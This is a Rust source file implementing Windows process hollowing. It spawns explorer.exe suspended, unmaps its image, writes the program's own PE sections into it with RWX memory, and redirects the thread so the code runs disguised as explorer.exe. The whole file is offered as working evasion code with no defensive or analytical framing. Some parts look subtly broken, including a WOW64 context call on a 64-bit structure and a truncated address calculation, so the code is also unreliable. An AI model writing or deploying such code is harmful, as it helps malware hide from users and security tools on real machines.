// rust | src/inject.rs | runtime: Windows | цель: process hollowing через сырой FFI
#[cfg(windows)]
use std::ptr;
#[cfg(windows)]
use std::ffi::c_void;

#[cfg(windows)]
extern "system" {
    fn CreateFileA(lpfilename: *const u8, dwdesiredaccess: u32, dwsharemode: u32,
        lpsecurityattributes: *const c_void, dwcreationdisposition: u32,
        dwflagsandattributes: u32, htemplatefile: *const c_void) -> isize;
    fn ReadFile(hfile: isize, lpbuffer: *mut u8, nnumberofbytestoread: u32,
        lpnumberofbytesread: *mut u32, lpoverlapped: *const c_void) -> i32;
    fn GetFileSize(hfile: isize, lpfilesizehigh: *mut u32) -> u32;
    fn CloseHandle(hobject: isize) -> i32;
    fn CreateProcessA(lpapplicationname: *const u8, lpcommandline: *mut u8,
        lpprocessattributes: *const c_void, lpthreadattributes: *const c_void,
        binherithandles: i32, dwcreationflags: u32, lpenvironment: *const c_void,
        lpcurrentdirectory: *const u8, lpstartupinfo: *const c_void,
        lpprocessinformation: *mut c_void) -> i32;
    fn VirtualAllocEx(hprocess: isize, lpaddress: *const c_void, dwsize: usize,
        flallocationtype: u32, flprotect: u32) -> *mut c_void;
    fn WriteProcessMemory(hprocess: isize, lpbaseaddress: *const c_void,
        lpbuffer: *const c_void, nsize: usize, lpnumberofbyteswritten: *mut usize) -> i32;
    fn ResumeThread(hthread: isize) -> u32;
    fn GetModuleHandleA(lpmodulename: *const u8) -> isize;
    fn GetProcAddress(hmodule: isize, lpprocname: *const u8) -> Option<unsafe extern "system" fn() -> isize>;
    fn Wow64GetThreadContext(hthread: isize, lpcontext: *mut c_void) -> i32;
    fn Wow64SetThreadContext(hthread: isize, lpcontext: *const c_void) -> i32;
}

#[cfg(windows)]
#[repr(C)]
struct CONTEXT_X64 {
    p1_home: u64, p2_home: u64, p3_home: u64, p4_home: u64,
    p5_home: u64, p6_home: u64, context_flags: u32, mx_csr: u32,
    seg_cs: u16, seg_ds: u16, seg_es: u16, seg_fs: u16, seg_gs: u16, seg_ss: u16,
    eflags: u32, dr0: u64, dr1: u64, dr2: u64, dr3: u64, dr6: u64, dr7: u64,
    rax: u64, rcx: u64, rdx: u64, rbx: u64, rsp: u64, rbp: u64, rsi: u64, rdi: u64,
    r8: u64, r9: u64, r10: u64, r11: u64, r12: u64, r13: u64, r14: u64, r15: u64, rip: u64,
}

#[cfg(windows)]
const CONTEXT_ALL: u32 = 0x00100063;

#[cfg(windows)]
#[repr(C)]
#[derive(Clone, Copy)]
struct IMAGE_DOS_HEADER {
    e_magic: u16,
    _pad: [u8; 58],
    e_lfanew: i32,
}

#[cfg(windows)]
#[repr(C)]
#[derive(Clone, Copy)]
struct IMAGE_NT_HEADERS64 {
    signature: u32,
    machine: u16,
    number_of_sections: u16,
    _pad1: [u8; 12],
    size_of_optional_header: u16,
    _pad2: [u8; 2],
    magic: u16,
    _pad3: [u8; 106],
    address_of_entry_point: u32,
    image_base: u64,
    _pad4: [u8; 16],
    size_of_image: u32,
    size_of_headers: u32,
}

#[cfg(windows)]
#[repr(C)]
#[derive(Clone, Copy)]
struct IMAGE_SECTION_HEADER {
    name: [u8; 8],
    virtual_size: u32,
    virtual_address: u32,
    size_of_raw_data: u32,
    pointer_to_raw_data: u32,
    _pad: [u8; 16],
}

#[cfg(windows)]
fn read_self_exe() -> Option<Vec<u8>> {
    let path = std::env::current_exe().ok()?;
    let path_c = format!("{}\0", path.to_string_lossy().replace('/', "\\"));
    unsafe {
        let h = CreateFileA(path_c.as_ptr(), 0x80000000, 1, ptr::null(), 3, 0x80, ptr::null());
        if h == -1 { return None; }
        let size = GetFileSize(h, ptr::null_mut());
        if size == 0xFFFFFFFF { CloseHandle(h); return None; }
        let mut buf = vec![0u8; size as usize];
        let mut read = 0u32;
        ReadFile(h, buf.as_mut_ptr(), size, &mut read, ptr::null());
        CloseHandle(h);
        if read == size { Some(buf) } else { None }
    }
}

#[cfg(windows)]
fn parse_pe(data: &[u8]) -> Option<(u64, u32, u32, u32, Vec<IMAGE_SECTION_HEADER>)> {
    unsafe {
        let dos = (data.as_ptr() as *const IMAGE_DOS_HEADER).as_ref()?;
        if dos.e_magic != 0x5A4D { return None; }
        let nt = (data.as_ptr().add(dos.e_lfanew as usize) as *const IMAGE_NT_HEADERS64).as_ref()?;
        if nt.signature != 0x00004550 { return None; }

        let base = nt.image_base;
        let entry = nt.address_of_entry_point;
        let size_img = nt.size_of_image;
        let size_hdr = nt.size_of_headers;

        let sections_ptr = data.as_ptr().add(dos.e_lfanew as usize + 4 + 20 + nt.size_of_optional_header as usize) as *const IMAGE_SECTION_HEADER;
        let mut sections = Vec::new();
        for i in 0..nt.number_of_sections as usize {
            let s = &*sections_ptr.add(i);
            sections.push(*s);
        }
        Some((base, entry, size_img, size_hdr, sections))
    }
}

#[cfg(windows)]
pub fn self_inject() -> bool {
    let self_data = match read_self_exe() {
        Some(d) => d,
        None => return false,
    };
    let (base, entry_rva, size_img, size_hdr, sections) = match parse_pe(&self_data) {
        Some(p) => p,
        None => return false,
    };

    let windir = std::env::var("WINDIR").unwrap_or_else(|_| "C:\\Windows".into());
    let cmd = format!("{}\\explorer.exe\0", windir);

    #[repr(C)]
    struct STARTUP_INFO { cb: u32, _pad: [u8; 68] }
    #[repr(C)]
    struct PROCESS_INFO { h_process: isize, h_thread: isize, _pad: [u8; 8] }

    let si = STARTUP_INFO { cb: 76, _pad: [0; 68] };
    let mut pi = PROCESS_INFO { h_process: 0, h_thread: 0, _pad: [0; 8] };

    unsafe {
        let ok = CreateProcessA(
            ptr::null(), cmd.as_ptr() as *mut u8,
            ptr::null(), ptr::null(), 0, 0x00000004,
            ptr::null(), ptr::null(),
            &si as *const _ as *const c_void,
            &mut pi as *mut _ as *mut c_void,
        );
        if ok == 0 { return false; }

        let h_proc = pi.h_process;
        let h_thread = pi.h_thread;

        let ntdll = GetModuleHandleA(b"ntdll.dll\0".as_ptr());
        if ntdll == 0 { CloseHandle(h_thread); CloseHandle(h_proc); return false; }
        let unmap = match GetProcAddress(ntdll, b"NtUnmapViewOfSection\0".as_ptr()) {
            Some(f) => f,
            None => { CloseHandle(h_thread); CloseHandle(h_proc); return false; }
        };
        let nt_unmap: unsafe extern "system" fn(isize, *const c_void) -> i32 = std::mem::transmute(unmap);
        nt_unmap(h_proc, base as *const c_void);

        let alloc = VirtualAllocEx(h_proc, base as *const c_void, size_img as usize, 0x1000 | 0x2000, 0x40);
        if alloc.is_null() { CloseHandle(h_thread); CloseHandle(h_proc); return false; }

        let mut written = 0usize;
        WriteProcessMemory(h_proc, alloc, self_data.as_ptr() as *const c_void, size_hdr as usize, &mut written);

        for sec in &sections {
            let dst = (base as u32 + sec.virtual_address) as *const c_void;
            let src = self_data.as_ptr().add(sec.pointer_to_raw_data as usize) as *const c_void;
            WriteProcessMemory(h_proc, dst, src, sec.size_of_raw_data as usize, &mut written);
        }

        let mut ctx: CONTEXT_X64 = std::mem::zeroed();
        ctx.context_flags = CONTEXT_ALL;
        Wow64GetThreadContext(h_thread, &mut ctx as *mut _ as *mut c_void);
        ctx.rdx = base;
        ctx.rcx = base + entry_rva as u64;
        Wow64SetThreadContext(h_thread, &ctx as *const _ as *const c_void);

        ResumeThread(h_thread);
        CloseHandle(h_thread);
        CloseHandle(h_proc);
    }

    true
}

#[cfg(not(windows))]
pub fn self_inject() -> bool { false }